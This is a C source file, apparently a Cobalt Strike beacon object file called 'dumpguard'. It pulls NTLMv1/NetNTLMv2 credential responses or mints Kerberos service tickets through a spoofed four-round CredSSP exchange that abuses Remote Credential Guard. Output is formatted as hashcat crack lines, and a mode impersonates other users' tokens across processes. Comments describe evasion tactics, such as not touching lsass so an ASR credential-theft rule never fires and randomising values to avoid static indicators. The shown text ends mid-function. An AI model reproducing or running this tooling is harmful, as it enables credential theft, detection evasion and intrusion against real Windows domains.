//dumpguard.c - bof entry point for dumpguard
//remote credential guard ntlmv1 extraction via 4-round credssp negotiation

#include "beacon.h"
#include "dgb_types.h"
#include "dgb_buffer.h"
#include "dgb_api.h"
#include "dgb_server.h"
#include "dgb_ntlm_extract.h"
#include "dgb_triage.h"
#include "dgb_addcomputer.h"
#include "dgb_krb_flow.h"
#include "dgb_kerbtgs.h"

//verbosity flag (default quiet, 'verbose' keyword enables)
int g_dgbVerbose = 0;

//flow-quiet mode: all-mode + non-verbose downgrades per-identity error
//chatter to debug (DGB_ERR) and routes hash lines into an accumulator
int g_dgbFlowQuiet = 0;

//when set (all-mode non-verbose), handle_round4 appends results here
//instead of printing per-identity chunks
static DGB_OUT_ACC* g_dgbOutSink = NULL;

//kerbtgs target (kept off go_impl's stack frame - see chkstk threshold)
static wchar_t g_tgsSpn[256];
static wchar_t g_tgsDomain[256];

//luid:<hex> targeted identity: when set, run_dump_all impersonates only the
//identity whose token AuthenticationId matches (targeting modifier, not a
//mode - works with ntlmv2/kerbtgs)
static BOOL g_targetLuidSet = FALSE;
static ULONGLONG g_targetLuid = 0;

//ktstage:<N> kerbtgs crash bisection (see dgb_types.h). -1 = knob not passed
int g_ktStage = -1;
int g_ktStopped = 0;

//ktkey:raw / ktcname:<user> / ktauth:empty / ktcksum:null kerbtgs experiment
//knobs (see dgb_types.h)
int g_ktKeyRaw = 0;
wchar_t g_ktCname[128] = { 0 };
int g_ktAuthEmpty = 0;
int g_ktCksumNull = 0;
int g_ktCtype = 0;
int g_ktNeg = 0;
char g_ktTill[24] = { 0 };

//key-material auth vehicle (see dgb_types.h)
int g_dgbKeyMode = DGB_KEYMODE_NONE;
uint8_t g_dgbKeyBytes[32] = { 0 };
uint32_t g_dgbKeyLen = 0;


//credssp cred structures
typedef enum _CREDSSP_SUBMIT_TYPE {
    CredsspPasswordCreds        = 2,
    CredsspSchannelCreds        = 4,
    CredsspCertificateCreds     = 13,
    CredsspSubmitBufferBoth     = 50,
    CredsspSubmitBufferBothOld  = 51,
    CredsspCredEx               = 100,
} CREDSSP_SUBMIT_TYPE;

typedef struct _CREDSSP_CRED {
    CREDSSP_SUBMIT_TYPE Type;
    PVOID               pSchannelCred;
    PVOID               pSpnegoCred;
} CREDSSP_CRED;

typedef struct _CREDSSP_CRED_EX {
    CREDSSP_SUBMIT_TYPE Type;
    ULONG               Version;
    ULONG               Flags;
    ULONG               Reserved;
    CREDSSP_CRED        Cred;
} CREDSSP_CRED_EX;

#define CREDSSP_CRED_EX_VERSION 0
#define CREDSSP_FLAG_REDIRECT   0x00000001


//runtime self-signed cert for the credssp server binding hash (no static
//cert material is ever embedded). generated once per run and reused
//across identities in all-mode. the client never validates the cert; only
//the pubkey bytes matter, and they must match the DER presented to the
//client in the sspi loop, so the generated DER itself is fed to the loop.
//NO fallback to a static blob - generation failure is a hard error.

typedef struct _DG_RUN_CERT {
    PCCERT_CONTEXT ctx;   //owns the DER (pbCertEncoded / cbCertEncoded)
    DGB_BUFFER pubkey;     //copy of SubjectPublicKeyInfo.PublicKey (bit blob)
    DGB_BUFFER wire;       //4-byte LE length prefix + DER (sspi wire format)
} DGB_RUN_CERT;

static void dgb_free_run_cert(DGB_RUN_CERT* rc)
{
    if (rc->ctx) {
        CRYPT32$CertFreeCertificateContext(rc->ctx);
        rc->ctx = NULL;
    }
    DgbBufFree(&rc->pubkey);
    DgbBufFree(&rc->wire);
}

static BOOL dgb_make_run_cert(DGB_RUN_CERT* rc)
{
    MSVCRT$memset(rc, 0, sizeof(*rc));

    if (!g_api.pCertCreateSelfSignCertificate || !g_api.pCertStrToNameW) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] cannot generate the runtime cert (crypt32 unavailable)");
        return FALSE;
    }

    //random subject CN: 8-12 uppercase alphanumerics, no fixed strings
    wchar_t cn[32];
    static const char cs[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    uint8_t rnd[12];
    if (!DgbGenRandom(rnd, sizeof(rnd))) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] runtime cert: could not draw random bytes (BCryptGenRandom)");
        return FALSE;
    }
    uint32_t nChars = 8 + (rnd[0] % 5);
    cn[0] = L'C'; cn[1] = L'N'; cn[2] = L'=';
    for (uint32_t i = 0; i < nChars; i++) cn[3 + i] = (wchar_t)cs[rnd[(i + 1) % 12] % 36];
    cn[3 + nChars] = 0;

    //name blob. NOTE the param order: (dwCertEncodingType, pszX500, dwStrType)
    //- CERT_X500_NAME_STR is the STRTYPE, X509_ASN_ENCODING the encoding
    BYTE nameBuf[256];
    MSVCRT$memset(nameBuf, 0, sizeof(nameBuf));
    DWORD nameLen = sizeof(nameBuf);
    DGB_DBG("[DGB] runtime cert: subject '%ls'", cn);
    if (!g_api.pCertStrToNameW(X509_ASN_ENCODING, cn, CERT_X500_NAME_STR, NULL, nameBuf, &nameLen, NULL)) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] CertStrToNameW returned err=%u (subject '%ls')",
            (unsigned)DGB_GetLastError(), cn);
        return FALSE;
    }
    CERT_NAME_BLOB nameBlob;
    nameBlob.cbData = nameLen;
    nameBlob.pbData = nameBuf;

    //validity window: yesterday -> +1 year
    SYSTEMTIME stNow, stStart, stEnd;
    MSVCRT$memset(&stNow, 0, sizeof(stNow));
    g_api.pGetSystemTime(&stNow);
    stStart = stEnd = stNow;
    if (g_api.pSystemTimeToFileTime && g_api.pFileTimeToSystemTime) {
        FILETIME ft;
        ULONGLONG t;

        MSVCRT$memset(&ft, 0, sizeof(ft));
        g_api.pSystemTimeToFileTime(&stNow, &ft);
        t = ((ULONGLONG)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
        t -= 24ULL * 3600ULL * 10000000ULL;  // -1 day
        ft.dwLowDateTime = (DWORD)(t & 0xFFFFFFFFULL);
        ft.dwHighDateTime = (DWORD)(t >> 32);
        g_api.pFileTimeToSystemTime(&ft, &stStart);

        MSVCRT$memset(&ft, 0, sizeof(ft));
        g_api.pSystemTimeToFileTime(&stNow, &ft);
        t = ((ULONGLONG)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
        t += 365ULL * 24ULL * 3600ULL * 10000000ULL;  // +1 year
        ft.dwLowDateTime = (DWORD)(t & 0xFFFFFFFFULL);
        ft.dwHighDateTime = (DWORD)(t >> 32);
        g_api.pFileTimeToSystemTime(&ft, &stEnd);
    } else {
        //fallback: crude year shift if the filetime fns are missing
        if (stStart.wYear > 1601) stStart.wYear -= 1;
        stEnd.wYear += 1;
    }

    //force a 2048-bit RSA key via the Enhanced provider - the default base
    //provider generates 1024-bit keys, which W2K25-era schannel rejects with
    //SEC_E_INVALID_TOKEN when the client engages the server cert in round 2
    CRYPT_KEY_PROV_INFO keyProvInfo;
    MSVCRT$memset(&keyProvInfo, 0, sizeof(keyProvInfo));
    keyProvInfo.pwszContainerName = NULL;      //ephemeral
    keyProvInfo.pwszProvName = (LPWSTR)MS_ENH_RSA_AES_PROV_W;
    keyProvInfo.dwProvType = PROV_RSA_AES;
    keyProvInfo.dwFlags = 0;
    keyProvInfo.dwKeySpec = AT_KEYEXCHANGE;

    rc->ctx = g_api.pCertCreateSelfSignCertificate(
        (HCRYPTPROV_OR_NCRYPT_KEY_HANDLE)NULL, &nameBlob, 0, &keyProvInfo, NULL, &stStart, &stEnd, NULL);
    if (!rc->ctx) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] CertCreateSelfSignCertificate returned err=%u",
            (unsigned)DGB_GetLastError());
        return FALSE;
    }

    //extract the public key bit blob (pbData/cbData of
    //SubjectPublicKeyInfo.PublicKey)
    CRYPT_BIT_BLOB* bit = &rc->ctx->pCertInfo->SubjectPublicKeyInfo.PublicKey;
    if (!bit->pbData || bit->cbData == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] the generated cert has an empty public key");
        dgb_free_run_cert(rc);
        return FALSE;
    }
    DgbBufInit(&rc->pubkey, bit->cbData);
    DgbBufAppend(&rc->pubkey, bit->pbData, bit->cbData);
    if (rc->pubkey.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DGB] could not copy the cert public key");
        dgb_free_run_cert(rc);
        return FALSE;
    }

    //wire format for the sspi loop: 4-byte LE length prefix + DER (the
    //reference presents sizeof(cert_blob) INCLUDING the prefix as a
    //SECBUFFER_TOKEN)
    {
        uint32_t derLen = rc->ctx->cbCertEncoded;
        DgbBufInit(&rc->wire, 4 + derLen);
        uint8_t le[4] = { (uint8_t)(derLen & 0xFF), (uint8_t)((derLen >> 8) & 0xFF),
                          (uint8_t)((derLen >> 16) & 0xFF), (uint8_t)((derLen >> 24) & 0xFF) };
        DgbBufAppend(&rc->wire, le, 4);
        DgbBufAppend(&rc->wire, rc->ctx->pbCertEncoded, derLen);
        if (rc->wire.length != 4 + derLen) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] could not build the cert wire buffer");
            dgb_free_run_cert(rc);
            return FALSE;
        }
    }

    //verbose sanity: pubkey head + wire head - spots corruption at generation
    DGB_DBG("[DGB] runtime cert: CN=%ls der-len=%u pubkey-len=%u",
        cn, rc->ctx->cbCertEncoded, rc->pubkey.length);
    if (rc->pubkey.length >= 8) {
        DGB_DBG("[DGB] runtime cert: public-key[0:8]=%02X%02X%02X%02X%02X%02X%02X%02X",
            rc->pubkey.data[0], rc->pubkey.data[1], rc->pubkey.data[2], rc->pubkey.data[3],
            rc->pubkey.data[4], rc->pubkey.data[5], rc->pubkey.data[6], rc->pubkey.data[7]);
    }
    DGB_DBG("[DGB] runtime cert: wire[0:12]=%02X%02X%02X%02X %02X%02X%02X%02X %02X%02X%02X%02X",
        rc->wire.data[0], rc->wire.data[1], rc->wire.data[2], rc->wire.data[3],
        rc->wire.data[4], rc->wire.data[5], rc->wire.data[6], rc->wire.data[7],
        rc->wire.data[8], rc->wire.data[9], rc->wire.data[10], rc->wire.data[11]);
    return TRUE;
}


//helper to build spn from machine account

static void build_spn(const wchar_t* username, wchar_t* spnOut, uint32_t cap)
{
    //if username ends with $, build HOST/HOSTNAME
    uint32_t len = 0;
    while (username[len]) len++;

    if (len > 0 && username[len-1] == L'$') {
        //copy HOST/
        spnOut[0] = L'H'; spnOut[1] = L'O'; spnOut[2] = L'S';
        spnOut[3] = L'T'; spnOut[4] = L'/';

        //copy hostname uppercase without $
        uint32_t i;
        for (i = 0; i < len - 1 && i + 5 < cap - 1; i++) {
            wchar_t c = username[i];
            if (c >= L'a' && c <= L'z') c -= 32;
            spnOut[5 + i] = c;
        }
        spnOut[5 + i] = 0;
    } else {
        //default copy as-is
        uint32_t i;
        for (i = 0; i < len && i < cap - 1; i++) {
            spnOut[i] = username[i];
        }
        spnOut[i] = 0;
    }
}


//format nt response as hashcat line
//domain\user::hostname:ntresp:challenge

static void format_ntlm_line(
    const wchar_t* domain,
    const wchar_t* user,
    const DGB_BUFFER* ntResp,
    const uint8_t* challenge,
    char* lineOut,
    uint32_t cap)
{
    static const char hex[] = "0123456789ABCDEF";
    uint32_t pos = 0;

    //domain\user
    for (uint32_t i = 0; domain[i] && pos < cap - 1; i++) {
        lineOut[pos++] = (char)domain[i];
    }
    if (pos < cap - 1) lineOut[pos++] = '\\';
    for (uint32_t i = 0; user[i] && pos < cap - 1; i++) {
        lineOut[pos++] = (char)user[i];
    }
    if (pos < cap - 2) { lineOut[pos++] = ':'; lineOut[pos++] = ':'; }

    //get hostname
    wchar_t hostW[64] = {0};
    DWORD hostLen = 64;
    KERNEL32$GetComputerNameW(hostW, &hostLen);
    for (uint32_t i = 0; hostW[i] && pos < cap - 1; i++) {
        lineOut[pos++] = (char)hostW[i];
    }
    if (pos < cap - 2) { lineOut[pos++] = ':'; lineOut[pos++] = ':'; }

    //nt response hex
    for (uint32_t i = 0; i < ntResp->length && pos < cap - 2; i++) {
        lineOut[pos++] = hex[ntResp->data[i] >> 4];
        lineOut[pos++] = hex[ntResp->data[i] & 0xF];
    }
    if (pos < cap - 1) lineOut[pos++] = ':';

    //challenge actually used (hashcat needs it)
    for (uint32_t i = 0; i < 8 && pos < cap - 2; i++) {
        lineOut[pos++] = hex[challenge[i] >> 4];
        lineOut[pos++] = hex[challenge[i] & 0xF];
    }

    lineOut[pos] = 0;
}


//convert ansi to wide

static void ansi_to_wide(const char* src, wchar_t* dst, uint32_t dstCap)
{
    if (!dst || !dstCap) return;
    if (!src) { dst[0] = 0; return; }

    uint32_t i;
    for (i = 0; i < dstCap - 1 && src[i]; i++) {
        dst[i] = (wchar_t)(unsigned char)src[i];
    }
    dst[i] = 0;
}


//case-insensitive ascii compare

static BOOL str_ieq(const char* a, const char* b)
{
    if (!a || !b) return FALSE;
    while (*a && *b) {
        char ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca += 32;
        if (cb >= 'A' && cb <= 'Z') cb += 32;
        if (ca != cb) return FALSE;
        a++; b++;
    }
    return *a == *b;
}

//case-insensitive prefix match

static BOOL str_istarts(const char* s, const char* prefix)
{
    if (!s || !prefix) return FALSE;
    while (*prefix) {
        char cs = *s, cp = *prefix;
        if (cs >= 'A' && cs <= 'Z') cs += 32;
        if (cp >= 'A' && cp <= 'Z') cp += 32;
        if (cs != cp) return FALSE;
        s++; prefix++;
    }
    return TRUE;
}

//parse a hex value, with or without 0x prefix. returns FALSE on empty input,
//non-hex characters, or overflow

static BOOL parse_hex64(const char* s, ULONGLONG* out)
{
    if (!s || !out) return FALSE;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) s += 2;
    if (!*s) return FALSE;

    ULONGLONG v = 0;
    for (; *s; s++) {
        char c = *s;
        uint8_t d;
        if (c >= '0' && c <= '9') d = (uint8_t)(c - '0');
        else if (c >= 'a' && c <= 'f') d = (uint8_t)(c - 'a' + 10);
        else if (c >= 'A' && c <= 'F') d = (uint8_t)(c - 'A' + 10);
        else return FALSE;
        if (v & 0xF000000000000000ULL) return FALSE;  //overflow
        v = (v << 4) | d;
    }
    *out = v;
    return TRUE;
}

//parse exactly expectLen bytes of hex key material (2*expectLen chars, exact
//length required - no prefixes)

static BOOL parse_hex_bytes(const char* s, uint8_t* out, uint32_t expectLen)
{
    if (!s || !out || !expectLen) return FALSE;
    for (uint32_t i = 0; i < expectLen; i++) {
        int hi = -1, lo = -1;
        char c1 = s[2 * i], c2 = s[2 * i + 1];
        if (!c1 || !c2) return FALSE;
        if (c1 >= '0' && c1 <= '9') hi = c1 - '0';
        else if (c1 >= 'a' && c1 <= 'f') hi = c1 - 'a' + 10;
        else if (c1 >= 'A' && c1 <= 'F') hi = c1 - 'A' + 10;
        if (c2 >= '0' && c2 <= '9') lo = c2 - '0';
        else if (c2 >= 'a' && c2 <= 'f') lo = c2 - 'a' + 10;
        else if (c2 >= 'A' && c2 <= 'F') lo = c2 - 'A' + 10;
        if (hi < 0 || lo < 0) return FALSE;
        out[i] = (uint8_t)((hi << 4) | lo);
    }
    return s[2 * expectLen] == 0;
}

//format a luid for messages (avoids %llX - not every loader's printf has it).
//(distinct from dgb_triage.c's fmt_luid, which formats a LUID struct)

static void fmt_authid(ULONGLONG v, char* out, uint32_t cap)
{
    if (!out || !cap) return;
    if ((v >> 32) != 0) {
        MSVCRT$_snprintf(out, cap, "0x%X%08X", (uint32_t)(v >> 32), (uint32_t)v);
    } else {
        MSVCRT$_snprintf(out, cap, "0x%X", (uint32_t)v);
    }
    out[cap - 1] = 0;
}

//parse a small decimal value (stage numbers). returns FALSE on junk/empty.
//(dev builds only - only the debug knobs use these)

#ifndef DGB_PROD
static BOOL parse_dec32(const char* s, uint32_t* out)
{
    if (!s || !*s || !out) return FALSE;
    uint32_t v = 0;
    for (; *s; s++) {
        if (*s < '0' || *s > '9') return FALSE;
        uint32_t d = (uint32_t)(*s - '0');
        if (v > 0x19999999) return FALSE;  //overflow guard
        v = v * 10 + d;
    }
    *out = v;
    return TRUE;
}

//parse a SIGNED decimal value (checksum types can be negative)

static BOOL parse_deci(const char* s, int32_t* out)
{
    if (!s || !*s || !out) return FALSE;
    BOOL neg = FALSE;
    if (*s == '-') {
        neg = TRUE;
        s++;
        if (!*s) return FALSE;
    }
    uint32_t v = 0;
    for (; *s; s++) {
        if (*s < '0' || *s > '9') return FALSE;
        if (v > 0x19999999) return FALSE;
        v = v * 10 + (uint32_t)(*s - '0');
    }
    *out = neg ? -(int32_t)v : (int32_t)v;
    return TRUE;
}
#endif

//case-insensitive wide compare

static BOOL wstr_ieq(const wchar_t* a, const wchar_t* b)
{
    if (!a || !b) return FALSE;
    while (*a && *b) {
        wchar_t ca = *a, cb = *b;
        if (ca >= L'A' && ca <= L'Z') ca += 32;
        if (cb >= L'A' && cb <= L'Z') cb += 32;
        if (ca != cb) return FALSE;
        a++; b++;
    }
    return *a == *b;
}


//resolve the actual process identity for the hash line
//the extracted NTLMv1 response belongs to the user running the BOF,
//not to the machine account used for the AS-REQ

static void resolve_process_identity(wchar_t* domainOut, uint32_t domCap, wchar_t* userOut, uint32_t userCap)
{
    if (domainOut && domCap) domainOut[0] = 0;
    if (userOut && userCap) userOut[0] = 0;

    //GetUserNameExW(NameDnsDomain) returns "DOMAIN\user"
    if (g_api.pGetUserNameExW) {
        wchar_t buf[256];
        MSVCRT$memset(buf, 0, sizeof(buf));
        ULONG len = 256;
        if (g_api.pGetUserNameExW(NameDnsDomain, buf, &len)) {
            //split at last backslash
            int bs = -1;
            for (uint32_t i = 0; buf[i]; i++) {
                if (buf[i] == L'\\') bs = (int)i;
            }
            if (bs >= 0) {
                buf[bs] = 0;
                uint32_t i;
                for (i = 0; buf[i] && i < domCap - 1; i++) domainOut[i] = buf[i];
                domainOut[i] = 0;
                const wchar_t* u = buf + bs + 1;
                for (i = 0; u[i] && i < userCap - 1; i++) userOut[i] = u[i];
                userOut[i] = 0;
            }
        }
    }

    //username fallback via GetUserNameW
    if (userOut && userCap && !userOut[0] && g_api.pGetUserNameW) {
        DWORD ulen = userCap;
        if (!g_api.pGetUserNameW(userOut, &ulen)) {
            userOut[0] = 0;
        }
    }

    //graceful fallback
    if (domainOut && domCap && !domainOut[0]) {
        domainOut[0] = L'?'; if (domCap > 1) domainOut[1] = 0;
    }
    if (userOut && userCap && !userOut[0]) {
        userOut[0] = L'?'; if (userCap > 1) userOut[1] = 0;
    }
}


//parse space separated args

static int parse_args(char* args, int alen, char** argv, int maxArgs)
{
    int argc = 0;
    int i = 0;

    while (i < alen && argc < maxArgs) {
        //skip whitespace
        while (i < alen && (args[i] == ' ' || args[i] == '\t' || args[i] == '\0')) i++;
        if (i >= alen) break;

        //start of arg
        argv[argc++] = &args[i];

        //find end of arg
        while (i < alen && args[i] != ' ' && args[i] != '\t' && args[i] != '\0') i++;

        //null terminate
        if (i < alen) args[i++] = '\0';
    }

    return argc;
}


//format ntlmv2 blob as hashcat netntlmv2 (mode 5600) line
//user::domain:challenge:ntproof[16]:blob[rest]
//
//CRYPTO NOTE: the printed domain field is part of hashcat's HMAC identity
//input, not cosmetic. LSA computed this response with the UserName and an
//EMPTY LogonDomainName/ServerName we sent in the 0x202 request (matching the
//reference, which sends L"" for both and prints "%S:::" - empty domain).
//the printed domain must therefore be EMPTY, or hashcat can never crack it.

static void format_ntlmv2_line(
    const wchar_t* user,
    const wchar_t* domain,
    const DGB_BUFFER* blob,
    const uint8_t* challenge,
    char* lineOut,
    uint32_t cap)
{
    static const char hex[] = "0123456789ABCDEF";
    uint32_t pos = 0;

    for (uint32_t i = 0; user[i] && pos < cap - 1; i++) lineOut[pos++] = (char)user[i];
    if (pos < cap - 2) { lineOut[pos++] = ':'; lineOut[pos++] = ':'; }
    for (uint32_t i = 0; domain[i] && pos < cap - 1; i++) lineOut[pos++] = (char)domain[i];
    if (pos < cap - 1) lineOut[pos++] = ':';

    for (uint32_t i = 0; i < 8 && pos < cap - 2; i++) {
        lineOut[pos++] = hex[challenge[i] >> 4];
        lineOut[pos++] = hex[challenge[i] & 0xF];
    }
    if (pos < cap - 1) lineOut[pos++] = ':';

    for (uint32_t i = 0; i < blob->length && pos < cap - 2; i++) {
        if (i == 16 && pos < cap - 1) lineOut[pos++] = ':';  //ntproof | blob split
        lineOut[pos++] = hex[blob->data[i] >> 4];
        lineOut[pos++] = hex[blob->data[i] & 0xF];
    }

    lineOut[pos] = 0;
}


//round 4 handler: extract ntlm response and print the hash line, or mint a
//service ticket (kerbtgs) and print the kirbi.
//(kept out of go() to keep go()'s stack frame under the 4K chkstk threshold;
//noinline prevents gcc from folding it back into go())

static __attribute__((noinline)) BOOL handle_round4(DGB_SERVER_CTX* srvCtx, const DGB_BUFFER* c2s, BOOL ntlmv2,
                                                    BOOL kerbtgs, const wchar_t* tgsSpn, const wchar_t* tgsDomain)
{
    //identity of the (possibly impersonated) thread token - resolved before
    //extraction since the v2 request carries it in the UserName field
    wchar_t procDomain[128];
    wchar_t procUser[128];
    resolve_process_identity(procDomain, 128, procUser, 128);

    if (kerbtgs) {
        DGB_BUFFER kirbi = {0};
        BOOL ok = DgbServerRound4Kerb(srvCtx, c2s, tgsSpn, tgsDomain, procDomain, procUser, &kirbi);
        if (ok && kirbi.length > 0) {
            if (g_dgbOutSink) {
                DgbOutAccPrintf(g_dgbOutSink, "  kerbtgs    %ls\\%ls => %ls:\n  %s\n",
                    procDomain, procUser, tgsSpn, kirbi.data);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[DGB] kirbi (%ls) issued for %ls\\%ls:",
                    tgsSpn, procDomain, procUser);
                BeaconPrintf(CALLBACK_OUTPUT, "%s", kirbi.data);
            }
#ifndef DGB_PROD
        } else if (g_ktStopped) {
            //ktstage: clean stop before an RPC boundary - bisection step, not
            //a failure
            BeaconPrintf(CALLBACK_OUTPUT, "[DGB] ktstage: halted cleanly (no ticket minted by design)");
#endif
        } else {
            DGB_ERR( "[DGB] kerbtgs: could not mint the ticket");
        }
        DgbBufFree(&kirbi);
        return ok;
    }

    DGB_BUFFER ntResp = {0};
    if (!DgbServerRound4(srvCtx, c2s, ntlmv2, procUser, &ntResp)) {
        DGB_ERR("[DGB] NTLM extraction unsuccessful");
        return FALSE;
    }

    if (ntlmv2) {
        if (ntResp.length > 16) {
            char line[1024];
            //print the domain EXACTLY as sent in the 0x202 request - empty,
            //like the reference (the proof was computed over user + "")
            wchar_t emptyDom[1] = { 0 };
            format_ntlmv2_line(procUser, emptyDom, &ntResp, DgbNtlmGetChallenge(), line, 1024);
            if (g_dgbOutSink) {
                DgbOutAccPrintf(g_dgbOutSink, "  NetNTLMv2  %s\n", line);
            } else {
                BeaconPrintf(CALLBACK_OUTPUT, "[DGB] NetNTLMv2: %s", line);
            }
        } else {
            DGB_ERR("[DGB] NetNTLMv2 blob undersized (%u bytes)", ntResp.length);
        }
    } else {
        char line[512];
        format_ntlm_line(procDomain, procUser, &ntResp, DgbNtlmGetChallenge(), line, 512);
        if (g_dgbOutSink) {
            DgbOutAccPrintf(g_dgbOutSink, "  NTLMv1     %s\n", line);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "[DGB] NTLMv1: %s", line);
        }
    }
    DgbBufFree(&ntResp);
    return TRUE;
}


//sid helpers for the target-all loop (parsed manually from the public
//SID layout to avoid extra imports)

#define DGB_ALL_MAX_SIDS 512

typedef struct _DG_SID_ENTRY {
    uint8_t len;
    uint8_t bytes[68];
} DGB_SID_ENTRY;

static uint32_t sid_len_bytes(const uint8_t* sid)
{
    return 8 + 4 * sid[1];
}

//reference check (main.c is_domain_sid): authority == NT(5) and
//SubAuthority[0] == SECURITY_NT_NON_UNIQUE (21)
static BOOL is_domain_sid_bytes(const uint8_t* sid, uint32_t sidLen)
{
    if (!sid || sidLen < 12) return FALSE;
    if (sid[0] != 1) return FALSE;                //revision
    if (sid[1] < 1) return FALSE;                 //need at least one subauthority
    //identifier authority, 6 bytes big-endian; NT AUTHORITY = 5
    if (sid[2] != 0 || sid[3] != 0 || sid[4] != 0 || sid[5] != 0 || sid[6] != 0 || sid[7] != 5) return FALSE;
    uint32_t sub0;
    MSVCRT$memcpy(&sub0, sid + 8, 4);
    return sub0 == 21;
}

static BOOL sid_list_contains(const DGB_SID_ENTRY* list, uint32_t count, const uint8_t* sid, uint32_t len)
{
    for (uint32_t i = 0; i < count; i++) {
        if (list[i].len == len && MSVCRT$memcmp(list[i].bytes, sid, len) == 0) return TRUE;
    }
    return FALSE;
}

static void sid_to_str(const uint8_t* sid, char* out, uint32_t cap)
{
    MSVCRT$_snprintf(out, cap, "S-%u-%u", sid[0], sid[7]);
    uint8_t count = sid[1];
    if (count > 15) count = 15;
    for (uint32_t i = 0; i < count; i++) {
        uint32_t sub;
        MSVCRT$memcpy(&sub, sid + 8 + 4 * i, 4);
        uint32_t pos = 0;
        while (out[pos]) pos++;
        MSVCRT$_snprintf(out + pos, cap - pos, "-%u", sub);
    }
}


//never-touch process list: primaries are always local identities, so the
//opens can never yield a dumpable token - skip before OpenProcess. lsass
//above all: merely opening it trips the ASR credential-theft rule even
//read-only, so it must not be touched at all

static const wchar_t* DGB_ALL_SKIP_PROCS[] = {
    L"System", L"Registry", L"Secure System", L"Memory Compression",
    L"smss.exe", L"csrss.exe", L"wininit.exe", L"winlogon.exe",
    L"services.exe", L"lsass.exe", L"lsaiso.exe", L"fontdrvhost.exe",
    L"dwm.exe", L"spoolsv.exe",
};

static BOOL is_skip_process(const wchar_t* exeName)
{
    for (uint32_t i = 0; i < sizeof(DGB_ALL_SKIP_PROCS) / sizeof(DGB_ALL_SKIP_PROCS[0]); i++) {
        if (wstr_ieq(exeName, DGB_ALL_SKIP_PROCS[i])) return TRUE;
    }
    return FALSE;
}

//all-mode gate: foreign token DACLs grant full control to owner+SYSTEM only
//(Administrators get query-only; there is no privilege bypass on the token
//open path). non-SYSTEM all-mode could only ever dump the caller's own
//identity - which self-mode does without the sweep - so reject outright.
//S-1-5-18 = revision 1, one subauthority, NT authority (5), RID 18

static BOOL token_user_is_system(void)
{
    if (!g_api.pOpenProcessToken || !g_api.pGetTokenInformation) return FALSE;

    HANDLE tok = NULL;
    //-1 pseudo-handle for the current process; never an import
    if (!g_api.pOpenProcessToken((HANDLE)-1, TOKEN_QUERY, &tok)) return FALSE;

    BYTE buf[80];
    MSVCRT$memset(buf, 0, sizeof(buf));
    DWORD len = 0;
    BOOL isSys = FALSE;
    if (g_api.pGetTokenInformation(tok, TokenUser, buf, sizeof(buf), &len)) {
        TOKEN_USER* tu = (TOKEN_USER*)buf;
        const uint8_t* sid = (const uint8_t*)tu->User.Sid;
        if (sid && sid[0] == 1 && sid[1] == 1 &&
            sid[2] == 0 && sid[3] == 0 && sid[4] == 0 && sid[5] == 0 &&
            sid[6] == 0 && sid[7] == 5) {
            uint32_t sub0;
            MSVCRT$memcpy(&sub0, sid + 8, 4);
            isSys = (sub0 == 18);
        }
    }
    KERNEL32$CloseHandle(tok);
    return isSys;
}


//last flow-failure reason for the all-mode per-identity error lines

static char g_lastFlowError[96];

static void log_skip(const PROCESSENTRY32W* pe, const char* stage, DWORD gle)
{
    DGB_DBG("[DGB] all: skipping pid=%u %ls (%s gle=%u)", pe->th32ProcessID, pe->szExeFile, stage, gle);
}


//the full self-mode dump flow for one identity (4-round credssp dance +
//extraction). runs under whatever token the calling thread has.
//returns TRUE only when a hash line was actually produced.

static BOOL run_dump_flow(
    const wchar_t* domain,
    const wchar_t* username,
    const wchar_t* password,
    const wchar_t* spn,
    BOOL rainbow,
    BOOL ntlmv2,
    const DGB_RUN_CERT* rc,
    BOOL kerbtgs,
    const wchar_t* tgsSpn,
    const wchar_t* tgsDomain)
{
    g_lastFlowError[0] = 0;

    //init dynamic apis
    if (!DgbApiInit()) {
        DGB_ERR( "[DGB] API initialisation failed");
        MSVCRT$sprintf(g_lastFlowError, "API init unsuccessful");
        return FALSE;
    }

    //per-run challenge: random 8 bytes, or classic 1122334455667788 with
    //'rainbow' (v1 only)
    {
        uint8_t chal[8];
        uint16_t wrapSeq = 0;
        if (rainbow && !ntlmv2) {
            static const uint8_t rb[8] = { 0x11,0x22,0x33,0x44,0x55,0x66,0x77,0x88 };
            MSVCRT$memcpy(chal, rb, 8);
        } else {
            if (!DgbGenRandom(chal, 8) ||
                !DgbGenRandom((uint8_t*)&wrapSeq, sizeof(wrapSeq)) ||
                wrapSeq == 0) {
                //a garbage challenge would produce a valid-looking but
                //uncrackable hash line; a constant wrap-seq is a static IoC.
                //never emit either - fail the flow instead
                DGB_ERR( "[DGB] could not draw random bytes (BCryptGenRandom)");
                MSVCRT$sprintf(g_lastFlowError, "RNG failure");
                return FALSE;
            }
        }
        DgbNtlmSetChallenge(chal);
        DgbNtlmSetCredIsoSeq(wrapSeq);
        DGB_DBG("[DGB] challenge=%02X%02X%02X%02X%02X%02X%02X%02X wrap-seq=0x%04X",
            chal[0], chal[1], chal[2], chal[3], chal[4], chal[5], chal[6], chal[7],
            wrapSeq);
    }

    //init server ctx
    DGB_SERVER_CTX srvCtx;
    DgbServerInit(&srvCtx, domain, username, password);

    //acquire tsssp creds
    CredHandle cred;
    TimeStamp exp;
    MSVCRT$memset(&cred, 0, sizeof(cred));
    MSVCRT$memset(&exp, 0, sizeof(exp));

    CREDSSP_CRED_EX credEx;
    MSVCRT$memset(&credEx, 0, sizeof(credEx));
    credEx.Type = CredsspCredEx;
    credEx.Version = CREDSSP_CRED_EX_VERSION;
    credEx.Flags = CREDSSP_FLAG_REDIRECT;
    credEx.Cred.Type = CredsspSubmitBufferBoth;

    if (!g_api.pAcquireCredentialsHandleW) {
        DGB_ERR( "[DGB] AcquireCredentialsHandleW unavailable");
        MSVCRT$sprintf(g_lastFlowError, "AcquireCredentialsHandleW unavailable");
        DgbServerFree(&srvCtx);
        return FALSE;
    }

